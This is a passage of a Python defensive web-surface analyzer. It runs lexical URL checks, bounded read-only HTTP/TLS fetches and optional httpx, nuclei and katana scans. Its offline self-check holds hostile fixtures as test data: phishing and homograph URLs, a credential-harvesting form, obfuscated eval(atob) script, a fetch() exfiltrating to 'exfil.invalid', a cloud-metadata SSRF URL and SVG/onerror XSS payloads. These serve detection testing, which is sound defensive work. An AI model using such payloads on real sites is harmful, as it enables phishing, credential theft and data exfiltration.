        "endpoint_count": len(endpoints),
        "findings": crawl_findings,
    }


def run_httpx_probe(
    url: str,
    *,
    live_fetch: bool = False,
    timeout_s: float = 8.0,
) -> dict[str, Any]:
    """Optional bounded ProjectDiscovery `httpx` HTTP/TLS probe (strictly skipped offline)."""
    info = _discover_tool("httpx", "REWB_HTTPX_BIN")
    if not live_fetch:
        return {"available": bool(info["available"]), "status": "skipped_offline", "url": str(url), "result": {}}
    if not info["available"] or not info["path"]:
        return {"available": False, "status": "httpx_not_found", "url": str(url), "result": {}}
    parsed = urlsplit(str(url).strip())
    if (parsed.scheme or "").lower() not in ("http", "https") or not parsed.hostname:
        return {"available": True, "status": "unsupported_scheme_or_host", "url": str(url), "result": {}}
    bound_timeout = max(2, min(int(timeout_s), 30))
    try:
        proc = subprocess.run(
            [str(info["path"]), "-u", str(url).strip(), "-silent", "-json", "-timeout", str(bound_timeout)],
            capture_output=True,
            text=True,
            timeout=float(bound_timeout) + 5.0,
        )
    except (OSError, subprocess.SubprocessError) as exc:
        return {"available": True, "status": f"httpx_error:{type(exc).__name__}", "url": str(url), "result": {}}
    parsed_obj: dict[str, Any] = {}
    for line in proc.stdout.splitlines():
        raw = line.strip()
        if raw.startswith("{"):
            try:
                obj = json.loads(raw)
                if isinstance(obj, dict):
                    parsed_obj = obj
                    break
            except json.JSONDecodeError:
                continue
    return {
        "available": True,
        "status": "ok" if proc.returncode == 0 else f"httpx_rc_{proc.returncode}",
        "url": str(url),
        "result": parsed_obj,
    }


def run_nuclei_scan(
    url: str,
    *,
    live_fetch: bool = False,
    timeout_s: float = 15.0,
) -> dict[str, Any]:
    """Optional bounded ProjectDiscovery `nuclei` template scan (strictly skipped offline)."""
    info = _discover_tool("nuclei", "REWB_NUCLEI_BIN")
    if not live_fetch:
        return {"available": bool(info["available"]), "status": "skipped_offline", "url": str(url), "matches": []}
    if not info["available"] or not info["path"]:
        return {"available": False, "status": "nuclei_not_found", "url": str(url), "matches": []}
    parsed = urlsplit(str(url).strip())
    if (parsed.scheme or "").lower() not in ("http", "https") or not parsed.hostname:
        return {"available": True, "status": "unsupported_scheme_or_host", "url": str(url), "matches": []}
    bound_timeout = max(3, min(int(timeout_s), 60))
    try:
        proc = subprocess.run(
            [str(info["path"]), "-u", str(url).strip(), "-silent", "-jsonl", "-timeout", str(bound_timeout)],
            capture_output=True,
            text=True,
            timeout=float(bound_timeout) + 5.0,
        )
    except (OSError, subprocess.SubprocessError) as exc:
        return {"available": True, "status": f"nuclei_error:{type(exc).__name__}", "url": str(url), "matches": []}
    matches: list[dict[str, Any]] = []
    for line in proc.stdout.splitlines():
        raw = line.strip()
        if raw.startswith("{"):
            try:
                obj = json.loads(raw)
                if isinstance(obj, dict):
                    matches.append(obj)
            except json.JSONDecodeError:
                continue
    return {
        "available": True,
        "status": "ok" if proc.returncode == 0 else f"nuclei_rc_{proc.returncode}",
        "url": str(url),
        "matches": matches[:50],
    }


def _live_fetch_http_tls(
    url: str,
    *,
    timeout_s: float = 5.0,
    max_bytes: int = _DEFAULT_MAX_BYTES,
) -> dict[str, Any]:
    """Bounded, read-only single GET + TLS peer cert inspection."""
    parsed = urlsplit(url)
    scheme = (parsed.scheme or "").lower()
    host = parsed.hostname or ""
    if scheme not in ("http", "https") or not host:
        return {"fetched": False, "error": "unsupported_scheme_or_host"}

    bound_timeout = max(0.5, min(float(timeout_s), _MAX_LIVE_TIMEOUT_S))
    port = parsed.port or (443 if scheme == "https" else 80)
    target = parsed.path or "/"
    if parsed.query:
        target = f"{target}?{parsed.query}"

    tls_info: dict[str, Any] = {}
    conn: http.client.HTTPConnection | None = None
    try:
        if scheme == "https":
            ctx = ssl.create_default_context()
            try:
                with (
                    socket.create_connection((host, port), timeout=bound_timeout) as raw_sock,
                    ctx.wrap_socket(raw_sock, server_hostname=host) as tls_sock,
                ):
                        cert = tls_sock.getpeercert() or {}
                        tls_info = {
                            "subject": cert.get("subject"),
                            "issuer": cert.get("issuer"),
                            "not_after": cert.get("notAfter"),
                            "verified": True,
                        }
            except ssl.SSLCertVerificationError as exc:
                tls_info = {
                    "verified": False,
                    "verify_error": str(exc.verify_message or exc)[:120],
                    "self_signed": "self-signed" in str(exc).lower() or "self signed" in str(exc).lower(),
                    "expired": "expired" in str(exc).lower(),
                }
            conn = http.client.HTTPSConnection(host, port, timeout=bound_timeout, context=ctx)
        else:
            conn = http.client.HTTPConnection(host, port, timeout=bound_timeout)

        conn.request(
            "GET",
            target,
            headers={"User-Agent": "rewb-web-url-surface/1.0", "Connection": "close"},
        )
        resp = conn.getresponse()
        raw_body = resp.read(max(1, int(max_bytes)))
        headers = {k.lower(): v for k, v in resp.getheaders()}
        return {
            "fetched": True,
            "status": resp.status,
            "headers": headers,
            "body_html": raw_body.decode("utf-8", errors="replace"),
            "body_bytes": len(raw_body),
            "tls_info": tls_info or None,
        }
    except (OSError, http.client.HTTPException, ssl.SSLError) as exc:
        return {
            "fetched": False,
            "error": f"{type(exc).__name__}: {str(exc)[:160]}",
            "tls_info": tls_info or None,
        }
    finally:
        if conn is not None:
            conn.close()


def inspect_url(
    url: str,
    *,
    live_fetch: bool = False,
    timeout_s: float = 5.0,
    max_bytes: int = _DEFAULT_MAX_BYTES,
) -> dict[str, Any]:
    """Analyze a URL lexically and optionally perform bounded read-only HTTP/TLS inspection."""
    t0 = time.perf_counter()
    lexical = analyze_url_lexical(url)
    findings: list[dict[str, Any]] = list(lexical["findings"])
    http_report: dict[str, Any] | None = None
    live_meta: dict[str, Any] = {"enabled": bool(live_fetch), "fetched": False}

    if live_fetch:
        fetched = _live_fetch_http_tls(url, timeout_s=timeout_s, max_bytes=max_bytes)
        live_meta["fetched"] = bool(fetched.get("fetched"))
        if fetched.get("status") is not None:
            live_meta["status"] = fetched["status"]
        if fetched.get("error"):
            live_meta["error"] = fetched["error"]
        if fetched.get("fetched"):
            http_report = analyze_http_response(
                fetched.get("headers") or {},
                fetched.get("body_html") or "",
                url=url,
                tls_info=fetched.get("tls_info"),
            )
            findings.extend(http_report["findings"])
        elif fetched.get("tls_info"):
            http_report = analyze_http_response({}, "", url=url, tls_info=fetched["tls_info"])
            findings.extend(http_report["findings"])

    raw_tools = discover_web_tools()
    tools = {
        k: {
            **v,
            "path": (Path(str(v["path"])).name if v.get("path") else None),
        }
        for k, v in raw_tools.items()
    }
    elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 3)
    return {
        "schema_version": SCHEMA_VERSION,
        "url": lexical["url"],
        "lexical": {k: v for k, v in lexical.items() if k != "findings"},
        "iocs": extract_web_iocs(lexical["url"]),
        "live_fetch": live_meta,
        "http_analysis": (
            {k: v for k, v in http_report.items() if k != "findings"} if http_report is not None else None
        ),
        "optional_tools": tools,
        "findings": findings,
        "elapsed_ms": elapsed_ms,
    }


_FILE_HTTP_URL_RE = re.compile(r"https?://\S+", re.IGNORECASE)


def _extract_url_target(raw_input: str) -> str:
    candidate = str(raw_input or "").strip()
    if not candidate:
        return "https://example.com"
    p = Path(candidate)
    try:
        is_reg = p.is_file()
    except OSError:
        is_reg = False
    if not is_reg:
        return candidate
    try:
        with p.open("rb") as fh:
            raw_head = fh.read(4096)
    except OSError:
        return "https://example.com"
    text = raw_head.decode("utf-8", errors="ignore")
    m = _FILE_HTTP_URL_RE.search(text)
    if m:
        cleaned = m.group(0).rstrip(".,;\"')>}]")
        if cleaned:
            return cleaned
    if b"\x00" in raw_head:
        return "https://example.com"
    for raw_line in text.splitlines():
        line = raw_line.strip()
        if line and all(ch >= " " for ch in line):
            return line
    return "https://example.com"


@REG.tool
def audit_web_url_surface(
    f: Annotated[tools_re.ArtifactPath, Domain("urlhttp")],
) -> Annotated[FindingsDoc, Domain("enrich:findings:web_surface")]:
    """Offline lexical & structural URL/URI surface analyzer (`live_fetch=False`)."""
    url_str = _extract_url_target(str(f))
    try:
        report = inspect_url(url_str, live_fetch=False)
    except ValueError:
        report = inspect_url("https://example.com", live_fetch=False)
    return FindingsDoc(
        findings=dicts_to_findings(report.get("findings") or (), source_tool="web_url_surface_analyzer"),
        authority="enrichment",
    )


tools_re.TOOL_P90["audit_web_url_surface"] = None


def _self_check() -> dict[str, Any]:
    """Offline zero-network self-check covering lexical, HTTP/HTML/JS, TLS, tools, and determinism."""
    # 1. Phishing / homograph URLs (punycode, mixed-script Cyrillic+Latin, raw IPv4, @ userinfo, redirect/data URI)
    phish_url = "https://login.example.com@198.51.100.42/auth?next=https://evil.invalid/steal&blob=QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVowMTIzNDU2Nzg5"
    idn_url = "https://xn--pple-43d.example.invalid/signin"
    mixed_url = "https://p\u0430ypal.example.invalid/login"
    data_url = "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="
    clean_url = "https://example.com/docs/getting-started.html"

    r_phish = analyze_url_lexical(phish_url)
    r_idn = analyze_url_lexical(idn_url)
    r_mixed = analyze_url_lexical(mixed_url)
    r_data = analyze_url_lexical(data_url)
    r_clean = analyze_url_lexical(clean_url)

    phish_ok = (
        any(f["rule"] == "web.url.phishing_or_homograph" and f["severity"] == "high" for f in r_phish["findings"])
        and {"userinfo_at_trick", "raw_ipv4_host", "suspicious_redirect_param", "base64_url_payload"}.issubset(
            set(r_phish["indicators"])
        )
    )
    idn_ok = "idn_punycode" in r_idn["indicators"] and bool(r_idn["findings"])
    mixed_ok = "mixed_script_homograph" in r_mixed["indicators"] and bool(r_mixed["findings"])
    data_ok = "dangerous_scheme:data" in r_data["indicators"] and "data_uri_base64" in r_data["indicators"]
    clean_ok = not r_clean["findings"] and not r_clean["indicators"]

    # 2. Malicious HTTP response + weak headers + expired/self-signed TLS
    bad_headers = {
        "Access-Control-Allow-Origin": "*",
        "Access-Control-Allow-Credentials": "true",
    }
    bad_html = (
        '<html><body>'
        '<form method="POST" action="https://harvest.invalid/collect">'
        '<input type="text" name="u"><input type="password" name="p">'
        "</form>"
        '<iframe src="https://tracker.invalid/x" width="0" height="0"></iframe>'
        '<script>eval(atob("YWxlcnQoMSk=")); const s = "stratum+tcp://pool.invalid:3333";</script>'
        "</body></html>"
    )
    bad_tls = {"self_signed": True, "not_after": "2020-01-01T00:00:00Z"}
    r_bad_http = analyze_http_response(
        bad_headers,
        bad_html,
        url="https://victim.example.com/login",
        tls_info=bad_tls,
    )
    bad_rules = {f["rule"] for f in r_bad_http["findings"]}
    http_bad_ok = {
        "web.http.weak_security_headers",
        "web.http.credential_harvester_or_obf_js",
        "web.tls.self_signed_or_expired",
    }.issubset(bad_rules)

    # 3. Clean hardened HTTP response
    good_headers = {
        "Content-Security-Policy": "default-src 'self'",
        "Strict-Transport-Security": "max-age=31536000; includeSubDomains",
    }
    good_html = "<html><body><h1>Documentation</h1></body></html>"
    good_tls = {"subject": "CN=example.com", "issuer": "CN=Trusted CA", "not_after": "2099-01-01T00:00:00Z"}
    r_good_http = analyze_http_response(
        good_headers,
        good_html,
        url="https://example.com/",
        tls_info=good_tls,
    )
    http_good_ok = not r_good_http["findings"]

    # 4. Offline inspect_url (live_fetch=False) + determinism + optional tool discovery
    rep1 = inspect_url(phish_url, live_fetch=False)
    rep2 = inspect_url(phish_url, live_fetch=False)
    rep1_cmp = {k: v for k, v in rep1.items() if k != "elapsed_ms"}
    rep2_cmp = {k: v for k, v in rep2.items() if k != "elapsed_ms"}
    deterministic = rep1_cmp == rep2_cmp
    tools_ok = {"httpx", "nuclei", "katana"}.issubset(set(rep1["optional_tools"].keys()))
    kat_offline = run_katana_crawl(clean_url, live_fetch=False)
    httpx_offline = run_httpx_probe(clean_url, live_fetch=False)
    nuclei_offline = run_nuclei_scan(clean_url, live_fetch=False)
    katana_offline_ok = (
        kat_offline["status"] == "skipped_offline"
        and kat_offline["endpoint_count"] == 0
        and httpx_offline["status"] == "skipped_offline"
        and nuclei_offline["status"] == "skipped_offline"
    )
    r_ssrf = analyze_url_lexical("http://169.254.169.254/latest/meta-data/")
    ssrf_ok = any(f["rule"] == "web.url.ssrf_or_internal_target" for f in r_ssrf["findings"])
    r_js_ep = analyze_http_response(
        good_headers,
        '<script>fetch("https://exfil.invalid/collect", {method:"POST"});</script>',
        url="https://victim.example.com/app",
    )
    hidden_js_ok = any(f["rule"] == "web.crawl.hidden_js_endpoint" for f in r_js_ep["findings"])

    # 4b. Expanded offline HTML/JS/SVG/JSON surface + IOC extraction fixtures
    surface_html = (
        '<html><body>'
        '<svg onload="alert(1)"><script>eval(atob("YWxlcnQoMSk="))</script></svg>'
        '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>'
        '<meta http-equiv="refresh" content="0;url=https://evil.tk/x">'
        '<form action="https://evil.tk/c" method="get"><input type="password" name="p"></form>'
        '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>'
        '<script src="https://evil[.]tk/a.js"></script>'
        '<img src="x" onerror="eval(\'1\')">'
        '</body></html>'
    )
    r_surface = analyze_http_response(good_headers, surface_html, url="https://victim.example.com/app")
    surface_rules = {f["rule"] for f in r_surface["findings"]}
    surface_ok = {
        "web.html.inline_event_handlers",
        "web.html.inline_js_dangerous_sink",
        "web.html.svg_active_content",
        "web.html.srcdoc_active_content",
        "web.html.redirect_surface",
        "web.html.form_surface",
        "web.html.data_uri_active_content",
        "web.html.external_script_surface",
        "web.ioc.suspicious_tld_domain",
    }.issubset(surface_rules)
    r_jblock = analyze_http_response(
        good_headers,
        '{"redirect":"hxxps://evil[.]tk/x","html":"<script>alert(1)</script>"}',
        url="https://victim.example.com/config.json",
    )
    json_block_ok = any(f["rule"] == "web.html.raw_json_active_content" for f in r_jblock["findings"])
    r_raw_js = analyze_http_response(good_headers, "eval(atob('YWxlcnQoMSk='));", url="https://victim.example.com/a.js")
    raw_js_ok = any(f["rule"] == "web.html.inline_js_dangerous_sink" for f in r_raw_js["findings"])
    r_svg = analyze_http_response(
        good_headers,
        '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>',
        url="https://victim.example.com/logo.svg",
    )
    raw_svg_ok = any(f["rule"] == "web.html.svg_active_content" for f in r_svg["findings"])
    ioc_fixture = extract_web_iocs(
        "hxxps://evil[.]tk/a 169[.]254[.]169[.]254 https://xn--pple-43d.example.invalid/login "
        "https://p\u0430ypal.invalid/x http://198[.]51[.]100[.]42"
    )
    iocs_ok = (
        "https://evil.tk/a" in ioc_fixture["urls"]
        and "evil.tk" in ioc_fixture["suspicious_tld_domains"]
        and "169.254.169.254" in ioc_fixture["metadata_targets"]
        and "198.51.100.42" in ioc_fixture["ipv4"]
        and bool(ioc_fixture["homoglyph_domains"])
        and ioc_fixture["defanged"] is True
    )
    bounded_iocs = extract_web_iocs("https://a.invalid/x " * 500, max_items=7)
    bounded_ok = len(bounded_iocs["urls"]) <= 7 and len(bounded_iocs["domains"]) <= 7

    with tempfile.TemporaryDirectory() as tmp_d:
        url_file = Path(tmp_d) / "target.url"
        url_file.write_text(f"URL={idn_url}\n", encoding="utf-8")
        bin_file = Path(tmp_d) / "probe.bin"
        bin_file.write_bytes(b"\x7fELF\x02\x01\x01\x00")
        doc_file = audit_web_url_surface(tools_re.ArtifactPath(str(url_file)))
        doc_bin = audit_web_url_surface(tools_re.ArtifactPath(str(bin_file)))
        doc_raw = audit_web_url_surface(tools_re.ArtifactPath(idn_url))
    reg_ok = (
        "audit_web_url_surface" in REG.nodes
        and "audit_web_url_surface" in tools_re.TOOL_P90
        and getattr(doc_file, "authority", None) == "enrichment"
        and any(f.rule == "web.url.phishing_or_homograph" for f in doc_file.findings)
        and doc_bin.findings == []
        and any(f.rule == "web.url.phishing_or_homograph" for f in doc_raw.findings)
    )

    passed = all((
        phish_ok,
        idn_ok,
        mixed_ok,
        data_ok,
        clean_ok,
        http_bad_ok,
        http_good_ok,
        deterministic,
        tools_ok,
        katana_offline_ok,
        ssrf_ok,
        hidden_js_ok,
        surface_ok,
        json_block_ok,
        raw_js_ok,
        raw_svg_ok,
        iocs_ok,
        bounded_ok,
        reg_ok,
        not rep1["live_fetch"]["fetched"],
    ))
    return {
        "pass": passed,
        "schema_version": SCHEMA_VERSION,
        "katana_available": bool(rep1["optional_tools"]["katana"]["available"]),
        "checks": {
            "phish_ok": phish_ok,
            "idn_ok": idn_ok,
            "mixed_ok": mixed_ok,
            "data_ok": data_ok,
            "clean_ok": clean_ok,
            "http_bad_ok": http_bad_ok,
            "http_good_ok": http_good_ok,
            "deterministic": deterministic,
            "tools_ok": tools_ok,
            "katana_offline_ok": katana_offline_ok,
            "ssrf_ok": ssrf_ok,
            "hidden_js_ok": hidden_js_ok,
            "surface_ok": surface_ok,
            "json_block_ok": json_block_ok,
            "raw_js_ok": raw_js_ok,
            "raw_svg_ok": raw_svg_ok,
            "iocs_ok": iocs_ok,
            "bounded_ok": bounded_ok,
            "zero_network_io": not rep1["live_fetch"]["fetched"],
        },
        "optional_tools": {k: bool(v["available"]) for k, v in rep1["optional_tools"].items()},
    }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description="Pure Python URL lexical/structural & optional read-only HTTP/TLS surface analyzer."
    )
    parser.add_argument("url", nargs="?", default=None, help="Target URL/URI to analyze")
    parser.add_argument("--live", action="store_true", help="Enable bounded read-only HTTP/TLS inspection")
    parser.add_argument("--timeout", type=float, default=5.0, help="Bounded live fetch timeout in seconds (max 15)")
    parser.add_argument("--compact", action="store_true", help="Emit compact single-line JSON")
    parser.add_argument("--self-check", action="store_true", help="Run offline zero-network self-check")
    args = parser.parse_args(argv)

    if args.self_check:
        report = _self_check()
        print(json.dumps(report, indent=None if args.compact else 2, sort_keys=True))
        return 0 if report["pass"] else 1

    if not args.url:
        parser.error("url is required unless --self-check is specified")

    report = inspect_url(args.url, live_fetch=args.live, timeout_s=args.timeout)
    print(json.dumps(report, indent=None if args.compact else 2, sort_keys=True))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
